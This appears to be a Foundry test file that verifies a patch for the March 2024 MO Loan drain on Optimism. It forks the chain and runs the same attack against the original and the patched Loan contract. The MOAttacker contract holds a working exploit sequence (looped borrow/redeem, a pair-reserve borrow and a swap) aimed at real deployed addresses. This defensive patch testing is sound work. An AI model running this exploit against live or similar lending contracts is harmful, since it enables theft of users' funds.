// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the MO Loan drain (Optimism, March 2024).
//
// The fix (patch/fix.diff): Loan.borrow() no longer claims MO out of the MO/USDT pair
// (90% to 0xdEaD, 10% to Loan) and sync()s it. The 10% MO cut that funded the supplier
// MO rewards and the referral reward is pulled from the borrower instead. price() reads
// that pair's reserves, so borrowing no longer moves the loan price.
//
// The patched runtime in patch/runtime/<address>.hex is patch/src/contracts/Loan.sol
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2024-03-MO_exp --match-path test/MO_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ILoanLike {
    function borrow(uint256 amount, uint256 duration) external;
    function redeem(uint256 index) external;
    function price() external view returns (uint256);
    function borrowOrders(address user, uint256 index)
        external
        view
        returns (uint256, uint256, uint256, uint256, uint256, uint256, bool);
}

interface IPairLike {
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterLike {
    function swapExactTokensForTokens(uint256, uint256, address[] calldata, address, uint256)
        external
        returns (uint256[] memory);
}

IERC20Like constant MO = IERC20Like(0x61445Ca401051c86848ea6b1fAd79c5527116AA1);
IERC20Like constant USDT = IERC20Like(0x94b008aA00579c1307B0EF2c499aD98a8ce58e58);
ILoanLike constant LOAN = ILoanLike(0xAe7b6514Af26BcB2332FEA53B8Dd57bc13A7838E);
address constant APPROVE_PROXY = 0x9D8355a8D721E5c79589ac0aB49BC6d3e0eF7C3F;
IRouterLike constant ROUTER = IRouterLike(0x9eADD135641f8b8cC4E060D33d63F8245f42bE59);
IPairLike constant PAIR = IPairLike(0x4a6E0fAd381d992f9eB9C037c8F78d788A9e8991);

/// The DeFiHackLabs attack from test/MO_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions. Same calls, same constants.
contract MOAttacker {
    uint256 private moBalance;

    function run() external {
        MO.approve(APPROVE_PROXY, type(uint256).max);
        USDT.approve(APPROVE_PROXY, type(uint256).max);
        moBalance = MO.balanceOf(address(this));
        uint256 i = 0;
        while (i < 80) {
            try this.doSomeBorrow(i) {} catch {
                break;
            }
            i++;
        }
        LOAN.borrow(MO.balanceOf(address(PAIR)) - 1, 0);
        MO.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(MO);
        path[1] = address(USDT);
        MO.transfer(address(ROUTER), 10);
        ROUTER.swapExactTokensForTokens(3, 0, path, address(this), block.timestamp + 100);
    }

    function doSomeBorrow(uint256 i) public {
        LOAN.borrow(moBalance, 0);
        LOAN.redeem(i);
    }
}

contract MOPatchTest is Test {
    uint256 constant SEED_MO = 62_147_724; // deal() in testExploit
    string constant PATCHED_RUNTIME = "patch/runtime/0xae7b6514af26bcb2332fea53b8dd57bc13a7838e.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 117_395_511);
        vm.label(address(LOAN), "Loan");
        vm.label(address(PAIR), "MO/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(address(LOAN), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (MOAttacker attacker) {
        attacker = new MOAttacker{salt: bytes32(uint256(0x4d4f))}();
        deal(address(MO), address(attacker), SEED_MO);
    }

    function _reserves() internal view returns (uint256 mo, uint256 usdt) {
        (uint112 r0, uint112 r1,) = PAIR.getReserves(); // token0 = MO, token1 = USDT
        return (r0, r1);
    }

    /// Control: on the original Loan the attack drains ~572,316 USDT.
    function test_vulnerable_exploitDrainsUsdt() public {
        uint256 loanBefore = USDT.balanceOf(address(LOAN));
        MOAttacker attacker = _newAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        (uint256 moReserve,) = _reserves();
        emit log_named_decimal_uint("vulnerable: attacker USDT", profit, 6);
        emit log_named_decimal_uint("vulnerable: Loan USDT lost", loanBefore - USDT.balanceOf(address(LOAN)), 6);
        emit log_named_uint("vulnerable: pair MO reserve after", moReserve);
        assertGt(profit, 570_000e6, "vulnerable Loan should be drained");
    }

    /// The same attack against the patched Loan reverts; Loan and the pair keep everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 loanUsdtBefore = USDT.balanceOf(address(LOAN));
        (uint256 moBefore, uint256 usdtBefore) = _reserves();
        uint256 priceBefore = LOAN.price();

        MOAttacker attacker = _newAttacker();
        vm.expectRevert();
        attacker.run();

        (uint256 moAfter, uint256 usdtAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("patched: Loan USDT", USDT.balanceOf(address(LOAN)), 6);
        emit log_named_uint("patched: pair MO reserve", moAfter);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(MO.balanceOf(address(attacker)), SEED_MO, "attacker keeps only its seed");
        assertEq(USDT.balanceOf(address(LOAN)), loanUsdtBefore, "Loan keeps its USDT");
        assertEq(moAfter, moBefore, "pair MO reserve untouched");
        assertEq(usdtAfter, usdtBefore, "pair USDT reserve untouched");
        assertEq(LOAN.price(), priceBefore, "price unchanged");
    }

    /// Root cause, not just the seed size: an attacker with enough MO to pay the fee can
    /// recycle collateral through borrow/redeem, but price() no longer moves and every
    /// cycle costs it the 10% MO fee instead of paying it more USDT.
    function test_patched_recyclingDoesNotMovePrice() public {
        _applyPatch();
        address user = makeAddr("recycler");
        uint256 moStart = 2 * SEED_MO;
        deal(address(MO), user, moStart);
        uint256 priceBefore = LOAN.price();
        (uint256 moReserveBefore,) = _reserves();

        vm.startPrank(user);
        MO.approve(APPROVE_PROXY, type(uint256).max);
        USDT.approve(APPROVE_PROXY, type(uint256).max);
        uint256 firstTotal;
        for (uint256 i = 0; i < 5; i++) {
            LOAN.borrow(SEED_MO, 0);
            (, uint256 total,,,,,) = LOAN.borrowOrders(user, i);
            if (i == 0) firstTotal = total;
            assertEq(total, firstTotal, "same collateral, same loan every cycle");
            assertEq(LOAN.price(), priceBefore, "borrow does not move price()");
            LOAN.redeem(i);
        }
        vm.stopPrank();

        (uint256 moReserveAfter,) = _reserves();
        emit log_named_uint("patched: price() before / after", priceBefore);
        emit log_named_decimal_uint("patched: USDT loan per cycle", firstTotal, 6);
        emit log_named_uint("patched: recycler MO after 5 cycles", MO.balanceOf(user));
        assertEq(moReserveAfter, moReserveBefore, "pair MO reserve untouched");
        assertEq(USDT.balanceOf(user), 0, "net zero USDT");
        assertEq(MO.balanceOf(user), moStart - 5 * (SEED_MO / 10), "each cycle costs the 10% fee");
    }

    /// An honest borrow/redeem still works: the loan is sized off price(), the collateral
    /// is returned in full on repayment, and the 10% fee stays in Loan for rewards.
    function test_patched_borrowAndRedeemStillWork() public {
        _applyPatch();
        address user = makeAddr("borrower");
        uint256 amount = 10_000 * 1e4; // 10,000 MO (4 decimals), ~7,400 USDT loan
        uint256 fee = amount / 10;
        deal(address(MO), user, amount + fee);
        uint256 loanMoBefore = MO.balanceOf(address(LOAN));
        uint256 expected = (amount * LOAN.price() * 8000) / 10000 / 1e4;

        vm.startPrank(user);
        MO.approve(APPROVE_PROXY, type(uint256).max);
        USDT.approve(APPROVE_PROXY, type(uint256).max);
        LOAN.borrow(amount, 0);
        assertEq(USDT.balanceOf(user), expected, "loan paid at 80% of collateral value");
        assertEq(MO.balanceOf(user), 0, "collateral + fee posted");
        assertEq(MO.balanceOf(address(LOAN)), loanMoBefore + amount + fee, "Loan holds collateral and fee");

        LOAN.redeem(0);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: honest loan", expected, 6);
        assertEq(USDT.balanceOf(user), 0, "loan repaid");
        assertEq(MO.balanceOf(user), amount, "full collateral returned");
        assertEq(MO.balanceOf(address(LOAN)), loanMoBefore + fee, "fee stays in Loan");
    }
}
